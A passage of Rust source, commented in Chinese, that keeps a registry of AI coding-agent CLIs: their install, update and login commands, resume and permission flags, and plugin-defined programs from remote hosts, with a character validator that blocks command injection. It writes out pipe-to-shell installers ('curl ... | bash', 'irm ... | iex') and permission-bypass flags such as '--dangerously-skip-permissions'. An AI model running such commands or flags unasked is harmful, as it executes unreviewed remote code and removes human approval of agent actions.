    /// 继续上一次对话的参数（内置预设的「继续上次」）
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub last: String,
}

impl ResumeDef {
    /// 写得对不对：`flag`、`subcommand` 至多一个，都没有的要有 `last`，都是平常的参数。
    pub fn check(&self) -> Result<(), String> {
        let written = |text: &str| !text.trim().is_empty();
        let ways = [&self.flag, &self.subcommand].map(|text| written(text));
        if ways == [true; 2] || (ways == [false; 2] && !written(&self.last)) {
            return Err(tr("resume 的 flag、subcommand 只能写一个，都不写时须有 last").to_string());
        }
        plain("resume", &[&self.flag, &self.subcommand, &self.last])
    }
}

/// 会写进命令行的几段（`key` 里的）：只收在哪种 shell 里都是原样的字，不能夹带别的命令。
fn plain(key: &str, texts: &[&str]) -> Result<(), String> {
    let ok = |c: char| c.is_ascii_alphanumeric() || "-_=.:/,@+ ".contains(c);
    match texts.iter().find(|text| !text.chars().all(ok)) {
        Some(text) => Err(tf!("{key} 中有不能写进参数的字符：{text}", key, text)),
        None => Ok(()),
    }
}

/// 能当命令名（清单 `[program]` 的 `bins`）：不带目录、不带参数。
pub fn bin_ok(bin: &str) -> bool {
    let bin = bin.trim();
    bin.starts_with(|c: char| c.is_ascii_alphanumeric())
        && (bin.chars()).all(|c| c.is_ascii_alphanumeric() || "-_.+".contains(c))
}

/// 一台主机上另有的：插件带来的程序，和哪些程序能开成对话。kuaid 照装着的插件算，握手时报
/// （[`crate::protocol::Hello::programs`]），各端收到后记下（[`hosted`]）。
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Hosted {
    /// 哪台主机（它的标识）：随会话列表推来的带着（握手时报的在 `Hello` 里，这里空着）
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub machine: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub extra: Vec<Defined>,
    /// 能开成对话的程序的编号（有插件做它的会话组）
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub chats: Vec<String>,
    /// 查得了订阅额度的程序的编号（有插件做它的额度组）
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub quotas: Vec<String>,
    /// 能用的插件带来的各样（命令、文件预览、主机来源……），见 [`crate::offers`]
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub offers: Vec<Offer>,
    /// 装着、现在不能用的插件带来的叫什么，见 [`crate::offers::name_of`]
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub idle: Vec<Idle>,
    /// 某种后缀的文件指定由谁打开：后缀 → `插件/编号`，见 [`crate::offers::opener`]
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub openers: BTreeMap<String, String>,
    /// 指定过是哪种托管平台的主机名 → 平台的编号，见 [`crate::hosting::forge_of`]
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub forges: BTreeMap<String, String>,
    /// 装着的插件、各组指定的提供方变过几次：装上、卸载没启用的，停用后马上又启用，上面几样前后一样，
    /// 有它各端也知道要再读一遍
    #[serde(default)]
    pub turn: u64,
}

struct Registry {
    /// 建过的各条，和照哪份定义建的
    made: Vec<(Defined, &'static Spec)>,
    /// 直接连着的那台的标识，见 [`hosted_here`]
    here: Option<String>,
    /// 各台主机上一次报的，一样的不再算
    told: BTreeMap<String, Hosted>,
    /// 变过几次，见 [`turn`]
    turn: u64,
    /// 插件带来的各家：报过的都留着，几台主机报的编号一样时是后报的那份。名字、图标照它认
    extra: Vec<&'static Spec>,
    /// 各台主机现在报着哪几家（主机的标识 → 那台的定义）
    defined: BTreeMap<String, Vec<&'static Spec>>,
    /// 各台主机上能开成对话的（主机的标识 → 程序的编号）
    chats: BTreeMap<String, BTreeSet<String>>,
    /// 各台主机上查得了额度的（主机的标识 → 程序的编号）
    quotas: BTreeMap<String, BTreeSet<String>>,
    /// 各台主机上插件带来的各样
    offers: BTreeMap<String, Vec<Offer>>,
    idle: BTreeMap<String, Vec<Idle>>,
    /// 各台主机上某种后缀的文件指定由谁打开
    openers: BTreeMap<String, BTreeMap<String, String>>,
    /// 各台主机上指定过是哪种托管平台的主机名
    forges: BTreeMap<String, BTreeMap<String, String>>,
    /// 各台主机上的各种 shell
    shells: BTreeMap<String, Vec<&'static crate::shell::Rule>>,
    /// 几台主机的合在一起：在屏幕上认提示符时说不清是哪台的
    prompts: &'static [&'static crate::shell::Rule],
}

impl Registry {
    /// 插件带来的、现在有主机报着的。
    fn live(&self) -> impl Iterator<Item = &'static Spec> {
        (self.extra.iter().copied()).filter(|spec| {
            let mut told = self.defined.values().flatten();
            told.any(|one| one.id == spec.id)
        })
    }
}

const fn empty_registry() -> RwLock<Registry> {
    RwLock::new(Registry {
        made: Vec::new(),
        here: None,
        told: BTreeMap::new(),
        turn: 0,
        extra: Vec::new(),
        defined: BTreeMap::new(),
        chats: BTreeMap::new(),
        quotas: BTreeMap::new(),
        offers: BTreeMap::new(),
        idle: BTreeMap::new(),
        openers: BTreeMap::new(),
        forges: BTreeMap::new(),
        shells: BTreeMap::new(),
        prompts: &[],
    })
}

#[cfg(not(test))]
fn registry_lock() -> &'static RwLock<Registry> {
    static REGISTRY: RwLock<Registry> = empty_registry();
    &REGISTRY
}

/// 这个包自己的测试里各个线程各记各的：一条测试报的程序不会让别的测试多看到一家。
#[cfg(test)]
fn registry_lock() -> &'static RwLock<Registry> {
    thread_local! {
        static REGISTRY: &'static RwLock<Registry> = Box::leak(Box::new(empty_registry()));
    }
    REGISTRY.with(|registry| *registry)
}

fn registry() -> std::sync::RwLockReadGuard<'static, Registry> {
    registry_lock().read().unwrap_or_else(|e| e.into_inner())
}

/// 记下主机 `host`（它的标识；kuaid 自己用空的）报的。
///
/// 一个进程里连着几台主机时，要在某一台上做的只看那台报的（[`Program::on`]、[`Program::all_on`]、
/// [`crate::shell::installed`]）：别的主机上的插件（或那台主机被人拿下）不能借它在这台上执行命令。认名字、
/// 图标、屏幕上的提示符用几台合在一起的，编号一样的照后报的。定义存下就不释放（[`Program`] 是表里一条的
/// 引用），换一次多留一份，量很小。
///
/// 进程名先到先得：表里的，这一份里排在前面的。不再报的不占。
pub fn hosted(host: &str, hosted: &Hosted) {
    let mut registry = registry_lock().write().unwrap_or_else(|e| e.into_inner());
    // 别的主机自称是这台
    if registry.here.as_deref() != Some(host) {
        note(&mut registry, host, hosted);
    }
}

/// 同 [`hosted`]，记的是直接连着的这台：电脑版、命令行是本机，网页是经它登录的那台。以后别的主机自称是
/// 它，报的不算。
pub fn hosted_here(host: &str, hosted: &Hosted) {
    let mut registry = registry_lock().write().unwrap_or_else(|e| e.into_inner());
    registry.here = Some(host.to_string());
    note(&mut registry, host, hosted);
}

/// 哪台主机报的变过几次：照它算出来存着的（预设），变了要重算。
pub fn turn() -> u64 {
    registry().turn
}

fn note(registry: &mut Registry, host: &str, hosted: &Hosted) {
    if registry.told.get(host) == Some(hosted) {
        return;
    }
    registry.told.insert(host.to_string(), hosted.clone());
    registry.turn += 1;
    let mut defined: Vec<&'static Spec> = Vec::new();
    let mut taken: BTreeSet<String> = (SPECS.iter())
        .flat_map(|spec| spec.bins.iter().map(|bin| bin.to_string()))
        .collect();
    for def in &hosted.extra {
        // 表里已有的编号不让它顶，报了两遍的留头一份
        let had = |spec: &Spec| spec.id == def.id;
        if def.id.is_empty() || SPECS.iter().any(had) || defined.iter().any(|spec| had(spec)) {
            continue;
        }
        let bins: Vec<String> = (def.bins.iter())
            .map(|bin| bin.trim().to_ascii_lowercase())
            .filter(|bin| bin_ok(bin) && taken.insert(bin.clone()))
            .collect();
        // 没变的、别的主机报过一样的：用原来那份
        let def = Defined {
            bins,
            ..def.clone()
        };
        let made = (registry.made.iter()).find_map(|(one, spec)| (*one == def).then_some(*spec));
        let spec = made.unwrap_or_else(|| {
            let spec = spec_of(&def);
            registry.made.push((def.clone(), spec));
            spec
        });
        defined.push(spec);
        match registry.extra.iter().position(|spec| spec.id == def.id) {
            Some(at) => registry.extra[at] = spec,
            None => registry.extra.push(spec),
        }
    }
    registry.defined.insert(host.to_string(), defined);
    let chats = hosted.chats.iter().cloned().collect();
    registry.chats.insert(host.to_string(), chats);
    let quotas = hosted.quotas.iter().cloned().collect();
    registry.quotas.insert(host.to_string(), quotas);
    (registry.offers).insert(host.to_string(), hosted.offers.clone());
    (registry.idle).insert(host.to_string(), hosted.idle.clone());
    (registry.openers).insert(host.to_string(), hosted.openers.clone());
    (registry.forges).insert(host.to_string(), hosted.forges.clone());
    let shells = crate::shell::rules(&hosted.offers, registry.prompts);
    registry.shells.insert(host.to_string(), shells);
    let mut prompts: Vec<&'static crate::shell::Rule> = Vec::new();
    for rule in registry.shells.values().flatten() {
        if !prompts.contains(rule) {
            prompts.push(rule);
        }
    }
    if prompts != registry.prompts {
        registry.prompts = Box::leak(prompts.into_boxed_slice());
    }
}

/// 主机 `host` 上的插件带来的各种 shell。
pub(crate) fn shells(host: &str) -> Vec<&'static crate::shell::Rule> {
    registry().shells.get(host).cloned().unwrap_or_default()
}

/// 各台主机上的合在一起：只在屏幕上认提示符、认名字用。
pub(crate) fn prompts() -> &'static [&'static crate::shell::Rule] {
    registry().prompts
}

/// 主机 `host` 上的插件带来的各样；各端照种类取用 [`crate::offers::of`]。
pub(crate) fn offers(host: &str) -> Vec<Offer> {
    registry().offers.get(host).cloned().unwrap_or_default()
}

/// `插件/编号` 这一样，报过它的主机上都是随 Kuai 提供的；没有主机报过的不算。
pub(crate) fn shipped(key: &str) -> bool {
    let registry = registry();
    let mut found = (registry.offers.values().flatten())
        .filter(|offer| offer.key() == key)
        .peekable();
    found.peek().is_some() && found.all(|offer| offer.builtin)
}

/// 主机 `host` 上装着、不能用的插件带来的。
pub(crate) fn idle(host: &str) -> Vec<Idle> {
    registry().idle.get(host).cloned().unwrap_or_default()
}

/// 主机 `host` 上某种后缀的文件指定由谁打开。
pub(crate) fn openers(host: &str) -> BTreeMap<String, String> {
    registry().openers.get(host).cloned().unwrap_or_default()
}

/// 主机 `host` 上指定过是哪种托管平台的主机名。
pub(crate) fn forges(host: &str) -> BTreeMap<String, String> {
    registry().forges.get(host).cloned().unwrap_or_default()
}

/// 照插件带来的定义建一条。写得不对的那几样当没写：是别的主机报来的。
fn spec_of(def: &Defined) -> &'static Spec {
    let keep = |text: &str| -> &'static str { Box::leak(text.trim().to_string().into_boxed_str()) };
    let keep_all = |list: &[String]| -> &'static [&'static str] {
        Box::leak(list.iter().map(|one| keep(one)).collect())
    };
    let given = |text: &str| (!text.trim().is_empty()).then(|| keep(text));
    let resume = def.resume.as_ref().filter(|resume| resume.check().is_ok());
    let args = def.args.as_ref().filter(|args| args.check().is_ok());
    let config = def.config.as_ref().filter(|one| one.check().is_ok());
    let newline = Some(def.newline.trim()).filter(|key| crate::keys::bytes(key, false).is_ok());
    let bins = keep_all(&def.bins);
    let mut spec = Spec {
        wait: def.wait,
        svg: keep(&def.icon),
        hue: hue_of(&def.color),
        // 内置预设：命令就是它的命令名
        preset: bins.first().map(|command| Builtin {
            command,
            resume: match resume.map_or("", |resume| resume.last.trim()) {
                "" => "",
                last => keep(&format!("{command} {last}")),
            },
        }),
        config_env: config.map(|config| keep(&config.env)),
        config_dir: config.map(|config| keep(&config.dir)),
        config_files: config.map_or(&[], |config| keep_all(&config.files)),
        config_also: config.map_or(&[], |config| keep_all(&config.also)),
        ..only(keep(&def.id), keep(&def.name), bins)
    };
    // 标志照编号取（[`logo_svg`]）
    spec.logo = (!spec.svg.is_empty()).then_some(spec.id);
    spec.setup = def.setup.clone().unwrap_or_default().kept();
    spec.term = Term {
        resume: resume.and_then(|resume| {
            let place = match (resume.flag.trim(), resume.subcommand.trim()) {
                ("", "") => return None,
                ("", sub) => Place::Subcommand(keep(sub)),
                (flag, _) => Place::Flag(keep(flag)),
            };
            Some(Resume {
                place,
                flags: keep_all(&resume.drop),
                valued: keep_all(&resume.drop_valued),
                optional: keep_all(&resume.drop_optional),
                subcommands: match place {
                    Place::Subcommand(sub) => Box::leak(Box::new([sub])),
                    Place::Flag(_) => &[],
                },
            })
        }),
        args: args.map(|args| Args {
            confirm: args.confirm().map(given),
            confirm_notes: [None; 4],
            confirm_more: keep_all(&args.drop),
            confirm_modes: CONFIRM_MODES,
            no_root_skip: false,
            model: ModelArg::Flags {
                model: keep(&args.model),
                effort: EffortArg::Flag(keep(&args.effort)),
            },
            effort_in_name: false,
            prompt: match args.prompt.trim() {
                "" => PromptArg::Dashes,
                flag => match flag.strip_suffix('=') {
                    Some(flag) => PromptArg::Equals(keep(flag)),
                    None => PromptArg::Flag(keep(flag)),
                },
            },
            many: &[],
            typed: "",
            models: Models::Plugin,
            common: &[],
        }),
        busy: keep_all(&def.busy),
        reply: def.reply.trim().chars().next(),
        newline: newline.map(keep),
        attach: def.attach,
        ..NO_TERM
    };
    Box::leak(Box::new(spec))
}

/// `#6950ef` → 0x6950EF；不是这样写的是 None。
pub fn hue_of(color: &str) -> Option<u32> {
    let hex = color.trim().strip_prefix('#')?;
    let whole = hex.len() == 6 && hex.bytes().all(|b| b.is_ascii_hexdigit());
    whole.then(|| u32::from_str_radix(hex, 16).ok()).flatten()
}

/// 标志 `logo` 的官方彩色版。用户给预设挑了颜色的不用它，照单色的形状填那种颜色；没有彩色版的（本来就是一种颜色、
/// 黑白的）是 None。
pub fn logo_art(logo: &str) -> Option<&'static str> {
    match logo {
        "antigravity" => Some(include_str!("../assets/art/antigravity.svg")),
        _ => None,
    }
}

/// 插件带来的程序的标志 `logo`（[`Spec::logo`]）的 SVG；程序表里的、没有主机报过的是 None。
pub fn logo_svg(logo: &str) -> Option<&'static str> {
    let registry = registry();
    let spec = (registry.extra.iter()).find(|spec| spec.logo == Some(logo))?;
    Some(spec.svg)
}

/// 不认得的编号（更新的 kuaid 表里加的）读成 [`Program::OTHER`]。
impl<'de> Deserialize<'de> for Program {
    fn deserialize<D: Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let id = String::deserialize(deserializer)?;
        Ok(Program::by_id(&id).unwrap_or(Program::OTHER))
    }
}

const fn only(id: &'static str, name: &'static str, bins: &'static [&'static str]) -> Spec {
    Spec {
        id,
        name,
        short: name,
        bins,
        logo: None,
        hue: None,
        svg: "",
        wait: None,
        setup: Setup {
            install: None,
            npm: None,
            update: None,
            login: None,
            status: None,
            no_log: None,
            bare: None,
            user_bin: None,
        },
        preset: None,
        term: Term {
            resume: None,
            finder: None,
            locks: None,
            hooks: None,
            busy: &[],
            reply: None,
            title_marks: &[],
            title_range: None,
            title_alerts: &[],
            title_tag: None,
            title_frame: None,
            args: None,
            server: None,
            service: &[],
            command_vars: &[],
            tell: None,
            newline: None,
            attach: false,
            veil: HIDDEN,
        },
        chat: None,
        quota: None,
        trust: None,
        skills: None,
        reads: &[],
        config_env: None,
        config_dir: None,
        config_files: &[],
        config_also: &[],
        settings: false,
        worktrees: None,
    }
}

const NO_SETUP: Setup = Setup {
    install: None,
    npm: None,
    update: None,
    login: None,
    status: None,
    no_log: None,
    bare: None,
    user_bin: None,
};

const NO_TERM: Term = Term {
    resume: None,
    finder: None,
    locks: None,
    hooks: None,
    busy: &[],
    reply: None,
    title_marks: &[],
    title_range: None,
    title_alerts: &[],
    title_tag: None,
    title_frame: None,
    args: None,
    server: None,
    service: &[],
    command_vars: &[],
    tell: None,
    newline: None,
    attach: false,
    veil: HIDDEN,
};

/// 看不见的一个字：各家去掉两头的空白时留着它。
const HIDDEN: &str = "\u{200b}";
/// Claude Code 的输入框去掉看不见的字，这样的话回车也不交；开头是空格的不当命令。
const SPACE: &str = " ";

/// 程序表。前五条是 [`Program`] 的常量，最后一条是 [`Program::OTHER`]；内置预设按这个先后。
static SPECS: [Spec; 14] = [
    Spec {
        id: "claude",
        name: "Claude Code",
        short: "Claude",
        bins: &["claude"],
        logo: Some("claude-code"),
        hue: Some(0xD97757),
        svg: "",
        wait: Some(3),
        setup: Setup {
            // 官方安装脚本：不要 Node.js，普通用户就能装（新开的 VPS 上常没有 npm，系统源的 Node.js
            // 又不够新）。Windows 上交给 `powershell`：终端里是 PowerShell、cmd 还是 Git Bash 都能运行
            install: Some(Install {
                unix: "curl -fsSL https://claude.ai/install.sh | bash",
                windows: r#"powershell -NoProfile -Command "irm https://claude.ai/install.ps1 | iex""#,
                node: false,
            }),
            npm: Some("@anthropic-ai/claude-code"),
            // 不论用什么装的都认
            update: Some("claude update"),
            login: Some("claude auth login"),
            status: Some(Status::Claude),
            no_log: None,
            bare: None,
            user_bin: Some(".local/bin"),
        },
        preset: Some(Builtin {
            command: "claude",
            resume: "claude -c",
        }),
        term: Term {
            resume: Some(Resume {
                place: Place::Flag("--resume"),
                flags: &["-c", "--continue", "--fork-session"],
                valued: &["--session-id"],
                optional: &["-r", "--resume"],
                subcommands: &[],
            }),
            finder: Some(Finder::Claude),
            locks: None,
            hooks: Some(Hooks::Claude),
            busy: &["esc to interrupt"],
            reply: Some('●'),
            // 2.1.332：干活时 ◐、◑ 每秒轮换，闲着是 ✳
            title_marks: &['\u{25D0}', '\u{25D1}', '\u{2733}'],
            title_range: None,
            title_alerts: &[],
            title_tag: None,
            title_frame: None,
            args: Some(Args {
                confirm: [
                    Some("--permission-mode plan"),
                    Some("--permission-mode acceptEdits"),
                    Some("--permission-mode auto"),
                    Some("--dangerously-skip-permissions"),
                ],
                confirm_notes: [None; 4],
                confirm_more: &[],
                confirm_modes: CONFIRM_MODES,
                // 2.1.332 实测：root 用 `--dangerously-skip-permissions` 一启动就报错退出
                no_root_skip: true,
                model: ModelArg::Flags {
                    model: "--model",
                    effort: EffortArg::Flag("--effort"),
                },
                effort_in_name: false,
                prompt: PromptArg::Dashes,
                many: &[
                    "--add-dir",
                    "--allowedTools",
                    "--allowed-tools",
                    "--betas",
                    "--disallowedTools",
                    "--disallowed-tools",
                    "--file",
                    "--mcp-config",
                    "--tools",
                ],
                typed: "",
                models: Models::ClaudeAliases,
                common: &["fable", "opus", "sonnet", "haiku"],
            }),
            server: None,
            service: &[],
            command_vars: &["CLAUDECODE"],
            tell: None,
            newline: None,
            attach: true,
            veil: SPACE,
        },
        chat: Some(Chat {
            inside: true,
            // root 上没有「完全访问」，用「自动」
            modes: &["full", "auto"],
            mode_notes: &[
                ("supervised", tr_key("使用新工具、打开新网站前先询问。")),
                ("edits", tr_key("自动接受所有文件修改。")),
                ("plan", tr_key("先制定计划，再修改文件。")),
                ("auto", tr_key("仅在操作可能不安全时询问。")),
                ("full", tr_key("从不询问，包括不安全的操作。")),
            ],
        }),
        quota: Some(Quota::Claude),
        trust: Some(Trust::Claude),
        skills: Some(Skills::Config(".claude")),
        reads: &[Skills::Config(".claude")],
        config_env: Some("CLAUDE_CONFIG_DIR"),
        config_dir: Some(".claude"),
        config_files: &[".claude.json", ".credentials.json"],
        config_also: &[],
        settings: true,
        worktrees: Some("/.claude/worktrees/"),
    },
    Spec {
        id: "codex",
        name: "Codex",
        short: "Codex",
        bins: &["codex"],
        logo: Some("openai"),
        hue: None,
        svg: "",
        wait: Some(3),
        setup: Setup {
            install: Some(Install {
                unix: "npm install -g @openai/codex",
                windows: "npm install -g @openai/codex",
                node: true,
            }),
            npm: Some("@openai/codex"),
            update: Some("npm i -g @openai/codex@latest"),
            login: Some("codex login"),
            status: Some(Status::Codex),
            no_log: None,
            bare: None,
            user_bin: None,
        },
        preset: Some(Builtin {
            command: "codex --no-alt-screen",
            resume: "codex resume --last --no-alt-screen",
        }),
        term: Term {
            resume: Some(Resume {
                place: Place::Subcommand("resume"),
                flags: &[],
                valued: &[],
                optional: &[],
                subcommands: &["resume", "fork"],
            }),
            finder: Some(Finder::Codex),
            locks: Some(Locks {
                dir: "thread-writer-locks",
                server: "app-server",
            }),
            hooks: Some(Hooks::Codex),
            busy: &["esc to interrupt"],
            reply: Some('•'),
            title_marks: &[],
            // 0.172：干活时是转圈的盲文点阵（⠋⠙⠹……），闲着不写
            title_range: Some(('\u{2800}', '\u{28FF}')),
            // 0.179：等批准、问了没答的
            title_alerts: &["[ ! ] Action Required | ", "[ . ] Action Required | "],
            title_tag: None,
            title_frame: None,
            args: Some(Args {
                confirm: [
                    Some("-s read-only"),
                    // 沙箱限在仓库里，里面的事不问
                    Some("-s workspace-write -a never"),
                    Some("--approve-for-me"),
                    Some("--dangerously-bypass-approvals-and-sandbox"),
                ],
                // 工作区沙箱加从不询问：命令也直接跑，越界的由沙箱拦下
                confirm_notes: [
                    None,
                    Some(tr_key(
                        "仓库内修改文件和运行命令无需确认；仓库外写入和联网将被直接拦截。",
                    )),
                    None,
                    None,
                ],
                confirm_more: &[
                    "--sandbox read-only",
                    "--ask-for-approval never",
                    "--yolo",
                    "--full-auto",
                ],
                confirm_modes: [Some("supervised"), None, Some("auto"), Some("full")],
                no_root_skip: false,
                model: ModelArg::Flags {
                    model: "-m",
                    effort: EffortArg::Config("model_reasoning_effort"),
                },
                effort_in_name: false,
                prompt: PromptArg::Dashes,
                many: &["-i", "--image"],
                // 不在启动时问要不要更新：Windows 上粘贴提示词后的回车会选中「更新」，Linux 上没人回答
                // 就一直停在那里
                typed: "-c check_for_update_on_startup=false",
                models: Models::CodexCache,
                common: &["gpt-6.2-sol", "gpt-6-astra"],
            }),
            server: None,
            service: &[],
            command_vars: &["CODEX_THREAD_ID"],
            tell: None,
            newline: Some("alt+enter"),
            attach: true,
            veil: HIDDEN,
        },
        chat: Some(Chat {
            inside: true,
            modes: &["auto"],
            mode_notes: &[
                (
                    "supervised",
                    tr_key("仅可信命令（如 ls、cat）直接运行，其余先询问。"),
                ),
                ("edits", tr_key("修改工作区外的文件或联网前先询问。")),
                ("auto", tr_key("仅在操作可能不安全时询问。")),
                ("full", tr_key("联网及访问主机文件均不受限。")),
            ],
        }),
        quota: Some(Quota::Codex),
        trust: Some(Trust::Codex),
        skills: Some(Skills::Home(".agents/skills")),
        reads: &[Skills::Home(".agents/skills")],
        config_env: Some("CODEX_HOME"),
        config_dir: Some(".codex"),
        config_files: &["auth.json", "config.toml"],
        config_also: &[],
        settings: false,
        worktrees: Some("/.codex/worktrees/"),
    },
    Spec {
        id: "opencode",
        name: "OpenCode",
        short: "OpenCode",
        bins: &["opencode"],
        logo: Some("opencode"),
        hue: None,
        svg: "",
        wait: Some(2),
        setup: Setup {
            // OpenCode 2 在 `@opencode/cli` 上（`opencode-ai` 还停在 1.x）
            install: Some(Install {
                unix: "npm install -g @opencode/cli",
                windows: "npm install -g @opencode/cli",
                node: true,
            }),
            npm: Some("@opencode/cli"),
            update: Some("opencode upgrade"),
            login: Some("opencode auth login"),
            status: Some(Status::OpenCode),
            no_log: None,
            bare: None,
            user_bin: None,
        },
        // 完整的界面（用备用屏）：`opencode mini` 不占满屏幕，可是进去以后换不了模型
        preset: Some(Builtin {
            command: "opencode",
            resume: "opencode -c",
        }),
        term: Term {
            resume: Some(Resume {
                place: Place::Flag("--session"),
                flags: &["-c", "--continue", "--fork"],
                valued: &["-s", "--session"],
                optional: &[],
                subcommands: &[],
            }),
            finder: Some(Finder::OpenCode),
            locks: None,
            hooks: None,
            busy: &["esc interrupt"],
            reply: None,
            title_marks: &[],
            title_range: None,
            // 2.3.2
            title_alerts: &[],
            title_tag: Some("OC | "),
            title_frame: None,
            args: Some(Args {
                confirm: [None, None, Some("--auto"), None],
                confirm_notes: [None; 4],
                confirm_more: &[],
                confirm_modes: [None; 4],
                no_root_skip: false,
                model: ModelArg::Run,
                effort_in_name: false,
                prompt: PromptArg::Equals("--prompt"),
                many: &[],
                typed: "",
                models: Models::OpenCode,
                common: &["openai/gpt-6.2-sol"],
            }),
            server: Some(Server {
                standalone: "--standalone",
                url: "--server",
                skip: &[
                    "upgrade",
                    "update",
                    "uninstall",
                    "acp",
                    "api",
                    "debug",
                    "auth",
                    "mcp",
                    "plugin",
                    "models",
                    "stats",
                    "session",
                    "service",
                    "reload",
                    "pair",
                    "serve",
                ],
            }),
            service: &["serve"],
            command_vars: &["OPENCODE_SESSION_ID"],
            tell: None,
            newline: None,
            attach: true,
            veil: HIDDEN,
        },
        chat: Some(Chat {
            inside: false,
            modes: &[],
            mode_notes: &[
                ("edits", tr_key("默认代理，按配置的权限执行工具。")),
                ("plan", tr_key("只读代理，只规划，不修改文件。")),
            ],
        }),
        quota: None,
        trust: None,
        skills: Some(Skills::Home(".agents/skills")),
        reads: &[
            Skills::Config(".config/opencode"),
            Skills::Home(".claude/skills"),
            Skills::Home(".agents/skills"),
        ],
        config_env: None,
        config_dir: None,
        config_also: &[
            "XDG_CONFIG_HOME",
            "XDG_DATA_HOME",
            "XDG_STATE_HOME",
            "XDG_CACHE_HOME",
        ],
        config_files: &[],
        settings: false,
        worktrees: None,
    },
    Spec {
        id: "agy",
        name: "Antigravity CLI",
        short: "Antigravity",
        bins: &["agy"],
        logo: Some("antigravity"),
        hue: Some(0x3186FF),
        svg: "",
        wait: None,
        setup: Setup {
            // 不在 npm 上，照它官网的说明装
            install: None,
            npm: None,
            update: Some("agy update"),
            login: Some("agy login"),
            status: Some(Status::Agy),
            no_log: Some("--log-file"),
            // 没有不加载 MCP 的开关。`--gemini_dir` 没写进帮助，它自己起更新程序时也这样传
            bare: Some(Bare {
                dir: "--gemini_dir",
                settings: "--settings",
                home: ".gemini",
                settings_file: "antigravity-cli/settings.json",
                login_files: &[
                    "antigravity-cli/antigravity-oauth-token",
                    "antigravity-cli/antigravity-oauth-token-unified",
                ],
            }),
            user_bin: None,
        },
        preset: Some(Builtin {
            command: "agy",
            resume: "agy -c",
        }),
        term: Term {
            resume: Some(Resume {
                place: Place::Flag("--conversation"),
                flags: &["-c", "--continue"],
                valued: &["--conversation", "--resume", "-r"],
                optional: &[],
                subcommands: &[],
            }),
            finder: Some(Finder::Agy),
            locks: None,
            hooks: None,
            busy: &["esc to cancel"],
            reply: None,
            title_marks: &[],
            title_range: None,
            title_alerts: &[],
            title_tag: None,
            title_frame: Some(("Antigravity CLI · ", "")),
            args: Some(Args {
                confirm: [
                    Some("--mode plan"),
                    Some("--mode accept-edits"),
                    Some("--mode auto"),
                    Some("--dangerously-skip-permissions"),
                ],
                confirm_notes: [None; 4],
                confirm_more: &[],
                confirm_modes: CONFIRM_MODES,
                no_root_skip: false,
                model: ModelArg::Flags {
                    model: "--model",
                    effort: EffortArg::Flag("--effort"),
                },
                // `agy models` 列的是 `gemini-4-hydrogen-high`、`-low` 这样一档一个名字
                effort_in_name: true,
                // 交互运行第一条消息、之后留在会话里
                prompt: PromptArg::Flag("-i"),
                many: &[],
                typed: "",
                models: Models::Agy,
                common: &[],
            }),
            server: None,
            service: &["server", "run"],
            command_vars: &["ANTIGRAVITY_CONVERSATION_ID"],
            tell: Some(("AGY_CLI_OSC7501", "on")),
            newline: None,
            attach: true,
            veil: HIDDEN,
        },
        chat: None,
        quota: Some(Quota::Agy),
        trust: Some(Trust::Agy),
        skills: Some(Skills::Home(".gemini/config/skills")),
        reads: &[Skills::Home(".gemini/config/skills")],
        config_env: None,
        config_dir: None,
        config_also: &[],
        config_files: &[],
        settings: false,
        worktrees: None,
    },
    Spec {
        id: "pi",
        name: "pi",
        short: "pi",
        bins: &["pi"],
        logo: Some("pi"),
        hue: Some(0x4D9ABF),
        svg: "",
        wait: None,
        setup: Setup {
            install: Some(Install {
                unix: "npm install -g @earendil-works/pi-coding-agent",
                windows: "npm install -g @earendil-works/pi-coding-agent",
                node: true,
            }),
            npm: Some("@earendil-works/pi-coding-agent"),
            update: Some("pi update self"),
            // `pi auth login` 要写明哪一家；进去以后 `/login` 列出能登录的让人选
            login: Some("pi"),
            status: Some(Status::Pi),
            no_log: None,
            bare: None,
            user_bin: None,
        },
        preset: Some(Builtin {
            command: "pi",
            resume: "pi -c",
        }),
        term: Term {
            // 在这个目录里找这个会话，没有就新建：说第一句话之前它不写记录
            resume: Some(Resume {
                place: Place::Flag("--session-id"),
                flags: &["-c", "--continue", "-r", "--resume", "--no-session"],
                valued: &["--session", "--session-id", "--fork"],
                optional: &[],
                subcommands: &[],
            }),
            // 1.12.0
            title_frame: Some(("π - ", " - ")),
            command_vars: &["PI_CODING_AGENT"],
            args: Some(Args {
                // 没有权限模式：做什么都不问
                confirm: [None; 4],
                confirm_notes: [None; 4],
                confirm_more: &[],
                confirm_modes: [None; 4],
                no_root_skip: false,
                model: ModelArg::Flags {
                    model: "--model",
                    effort: EffortArg::Flag("--thinking"),
                },
                effort_in_name: false,
                prompt: PromptArg::Dashes,
                many: &[],
                typed: "",
                models: Models::Plugin,
                common: &[],
            }),
            ..NO_TERM
        },
        chat: None,
        quota: None,
        trust: Some(Trust::Pi),
        skills: Some(Skills::Home(".agents/skills")),
        reads: &[Skills::Config(".pi/agent"), Skills::Home(".agents/skills")],
        config_env: Some("PI_CODING_AGENT_DIR"),
        config_dir: Some(".pi/agent"),
        config_files: &["auth.json", "settings.json"],
        config_also: &["PI_CODING_AGENT_SESSION_DIR"],
        settings: false,
        worktrees: None,
    },
    Spec {
        skills: Some(Skills::Home(".agents/skills")),
        ..only("gemini", "Gemini CLI", &["gemini"])
    },
    only("aider", "Aider", &["aider"]),
    only("cursor-agent", "Cursor Agent", &["cursor-agent"]),
    only("amp", "Amp", &["amp"]),
    only("goose", "Goose", &["goose"]),
    only("crush", "Crush", &["crush"]),
    only("droid", "Droid", &["droid"]),
    only("auggie", "Auggie", &["auggie"]),
    only("other", "AI", &[]),
];

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn 编号不重复_进程名不重复() {
        let ids: Vec<_> = Program::all().map(|program| program.id).collect();
        let mut unique = ids.clone();
        unique.sort();
        unique.dedup();
        assert_eq!(unique.len(), ids.len());
        let bins: Vec<_> = Program::all().flat_map(|program| program.bins).collect();
        let mut unique = bins.clone();
        unique.sort();
        unique.dedup();
